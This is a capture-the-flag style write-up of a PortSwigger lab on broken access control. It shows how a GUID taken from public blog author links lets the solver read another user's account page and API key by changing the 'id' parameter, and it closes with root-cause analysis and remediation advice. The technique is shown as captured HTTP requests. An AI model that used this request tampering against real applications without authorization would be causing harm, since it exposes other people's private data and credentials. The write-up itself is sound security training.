# Lab: User ID Controlled by Request Parameter, with Unpredictable User IDs

**Difficulty:** Apprentice  
**Category:** Broken Access Control  
**Vulnerability:** IDOR (Insecure Direct Object Reference)  
**Impact:** Horizontal Privilege Escalation  
**PortSwigger Topic:** Access Control

---

## 1. Vulnerability Overview

This lab contains a horizontal privilege escalation vulnerability in the account page.

The application identifies users through unpredictable GUIDs instead of simple numeric IDs or usernames. However, the application fails to enforce proper authorization checks when retrieving account information.

An authenticated user can modify the `id` parameter in the account request to access another user's account information.

Although the GUIDs are unpredictable, the application exposes them through public blog author links.

By discovering Carlos's GUID and supplying it to the account endpoint, we can access his account information and retrieve his API key.

**Core vulnerability:** The application relies on a user-controlled identifier to retrieve account information without verifying that the authenticated user is authorized to access the requested account.

## 2. Initial Investigation

### Step 1: Authenticate to the Application

First, log in using the provided credentials:

```text
Username: wiener
Password: peter
```

After authentication, navigate to the My Account page.

Intercept the account request using Caido or Burp Suite.

### Step 2: Identify the Account Endpoint

The captured request:

```http
GET /my-account?id=72857175-88dc-4ef4-b7e8-0c86b14f2cb5 HTTP/1.1
Host: <LAB_HOST>
Cookie: session=<VALID_SESSION>
```

The important observation is:

```text
Endpoint: /my-account
Parameter: id
User ID: 72857175-88dc-4ef4-b7e8-0c86b14f2cb5
```

The application uses the `id` query parameter to identify which user's account information should be returned.

Initially, this GUID belongs to the authenticated user, Wiener.

**Investigation takeaway:**

Whenever an application uses a client-controlled parameter to select an account, profile, or other user-owned resource, test whether changing that identifier allows access to another user's data.

However, the challenge is that this application uses GUIDs, which are difficult to guess.

## 3. GUID Discovery — Finding Carlos's User ID

### Step 3: Investigate Public Blog Functionality

Instead of attempting to guess the GUID, investigate other application features that might expose user identifiers.

Navigate back to the homepage and inspect the blog posts.

Find a blog post written by Carlos.

Click on the author name `carlos` and observe the resulting URL.

The browser navigates to:

```http
GET /blogs?userId=ef758d2c-fe8d-489e-bac8-033c49847611 HTTP/1.1
Host: <LAB_HOST>
```

This reveals Carlos's GUID:

```text
ef758d2c-fe8d-489e-bac8-033c49847611
```

### Step 4: Verify the Source of the GUID

To understand why this works, inspect the blog response in Caido.

The response contains the following HTML:

```html
<span id="blog-author">
    <a href="/blogs?userId=ef758d2c-fe8d-489e-bac8-033c49847611">
        carlos
    </a>
</span>
```

This is the important discovery.

The application exposes the author's GUID inside the `href` attribute of the author link.

When a visitor clicks the author name, the application uses that GUID in the `userId` parameter to identify the author.

**Why does this matter?**

GUIDs are designed to be difficult to predict, but unpredictability does not guarantee confidentiality.

If an application exposes a GUID through a public feature, an attacker may discover it without brute-forcing or guessing identifiers.

In this case:

- Public functionality: Blog author links.
- Exposed identifier: Carlos's GUID.
- Identifier value: `ef758d2c-fe8d-489e-bac8-033c49847611`.

We now have the identifier required to test the account endpoint.

## 4. Source and Sink Identification

Understanding where an identifier originates and where it is used makes the vulnerability easier to investigate.

| Component | Location | Purpose |
|---|---|---|
| Source | Blog author link | Exposes Carlos's GUID |
| Parameter | `userId` | Identifies the blog author |
| Sink | `/my-account?id=` | Retrieves account information |
| Target | Carlos's account | Contains the API key |

The same user identifier is useful in two different application functionalities.

The blog functionality exposes the GUID, while the account functionality accepts it to retrieve account information.

This creates an opportunity to test for broken object-level authorization.

## 5. Exploitation — Horizontal Privilege Escalation

### Step 5: Modify the Account Request

Return to the previously captured `/my-account` request.

Send it to Caido Repeater or Burp Repeater.

Initially, the request contains Wiener's GUID:

```http
GET /my-account?id=72857175-88dc-4ef4-b7e8-0c86b14f2cb5 HTTP/1.1
Host: <LAB_HOST>
Cookie: session=<VALID_WIENER_SESSION>
```

Replace only the `id` parameter with Carlos's GUID:

```http
GET /my-account?id=ef758d2c-fe8d-489e-bac8-033c49847611 HTTP/1.1
Host: <LAB_HOST>
Cookie: session=<VALID_WIENER_SESSION>
```

Keep the authenticated Wiener's session cookie unchanged.

This is important because we want to verify whether a user authenticated as Wiener can access Carlos's account simply by modifying the identifier.

### Step 6: Analyze the Response

The modified request returns:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

More importantly, the account response contains:

```html
<div id="account-content">
    <p>Your username is: carlos</p>
    <div>Your API Key is: vQvyYPB5xeWiqLNhusqUG6zyDpt6q58L</div>
</div>
```

The critical observations are:

1. The authenticated session still belongs to Wiener.
2. The modified request contains Carlos's GUID.
3. The server returns Carlos's username.
4. The server exposes Carlos's API key.

This confirms that the application allows an authenticated user to access another user's account information without proper authorization.

**Important:** An HTTP `200 OK` response alone does not confirm IDOR. The actual account identity and returned information must be examined. Here, the username `carlos` confirms that the target account was successfully accessed.

## 6. Proof of Concept (PoC)

**Authentication:**

```text
Username: wiener
Password: peter
```

**Wiener's original GUID:**

```text
72857175-88dc-4ef4-b7e8-0c86b14f2cb5
```

**Carlos's discovered GUID:**

```text
ef758d2c-fe8d-489e-bac8-033c49847611
```

**Modified request:**

```http
GET /my-account?id=ef758d2c-fe8d-489e-bac8-033c49847611 HTTP/1.1
Host: <LAB_HOST>
Cookie: session=<WIENER_SESSION>
```

**Observed result:**

```text
Your username is: carlos

Your API Key is:
vQvyYPB5xeWiqLNhusqUG6zyDpt6q58L
```

The application returned Carlos's private account information while the request was authenticated as Wiener.

The API key was then used as the lab solution.

## 7. Payload and Request Breakdown

Unlike injection vulnerabilities, this attack does not require a special exploit payload.

The exploitation relies on modifying an application-controlled object identifier.

**Original parameter:**

```text
id=72857175-88dc-4ef4-b7e8-0c86b14f2cb5
```

This identifies Wiener's account.

**Modified parameter:**

```text
id=ef758d2c-fe8d-489e-bac8-033c49847611
```

This identifies Carlos's account.

The key testing technique is changing the object identifier while keeping the authenticated session unchanged.

This allows us to test whether the application verifies ownership or authorization before returning the requested resource.

## 8. Attack Flow

The complete investigation and exploitation flow:

```text
Authenticate as Wiener
        |
        v
Open My Account
        |
        v
Identify /my-account?id=
        |
        v
Capture Wiener's GUID
        |
        v
Investigate Public Blog Posts
        |
        v
Find Carlos's Blog Post
        |
        v
Inspect Author Link
        |
        v
Discover Carlos's GUID
        |
        v
Modify /my-account?id=
        |
        v
Keep Wiener's Session Cookie
        |
        v
Send Modified Request
        |
        v
Receive Carlos's Account Information
        |
        v
Extract API Key
        |
        v
Submit Lab Solution
```

## 9. Root Cause Analysis

The underlying issue is missing object-level authorization.

The application accepts a user-supplied GUID and uses it to retrieve account information.

However, it does not properly verify whether the authenticated user has permission to access the requested account.

A secure implementation should perform an authorization check before returning account information.

Conceptually, the vulnerable logic behaves like:

```text
requested_user = get_user(request.query.id)

return requested_user.account_information
```

The problem is that the requested user is retrieved without verifying whether the authenticated user is allowed to access that account.

A secure implementation should enforce ownership or an explicit authorization policy:

```text
requested_user = get_user(request.query.id)

if not authorized(current_user, requested_user):
    return 403 Forbidden

return requested_user.account_information
```

These are conceptual examples, not the actual application's source code.

## 10. Impact

In a real-world application, an IDOR vulnerability in an account endpoint may allow an authenticated attacker to access other users' private information.

Depending on the information exposed, the impact may include:

- Disclosure of API keys and other sensitive account credentials.
- Unauthorized access to personal or account-related information.
- Exposure of confidential user data.
- Potential access to additional services if disclosed credentials are valid elsewhere.

The actual impact depends on what the vulnerable endpoint returns and how the exposed information is used.

## 11. Remediation

**1. Enforce Server-Side Authorization**

Always verify whether the authenticated user is authorized to access the requested object.

**2. Do Not Rely on Unpredictable IDs**

GUIDs and UUIDs can make identifiers difficult to guess, but they must never replace authorization checks.

**3. Apply Object-Level Access Control**

For every request involving user-owned resources, verify ownership or the appropriate permission before returning data.

**4. Protect Sensitive Account Information**

API keys, tokens, and other confidential information should only be returned to properly authorized users.

**5. Perform Authorization Checks Consistently**

Apply the same authorization policy across account pages, APIs, profile endpoints, and other application functionalities.

## 12. Key Learning Points

- IDOR does not require predictable numeric IDs. GUID-based identifiers can also be vulnerable.
- Unpredictable identifiers are not an authorization mechanism.
- Public application functionality can expose identifiers that are useful for testing protected endpoints.
- Always investigate where an object identifier is generated, exposed, transmitted, and consumed.
- Modify one identifier at a time while maintaining the same authenticated session.
- Verify the returned username or object ownership instead of relying only on HTTP status codes.
- Horizontal privilege escalation occurs when one user accesses another user's resources at the same privilege level.
- Proper server-side object-level authorization is the actual security control.

---

**Final Finding:** Broken Access Control — IDOR leading to Horizontal Privilege Escalation.

**Root Cause:** Missing server-side authorization checks on the `/my-account` endpoint, allowing users to retrieve another user's account information by modifying the `id` parameter.
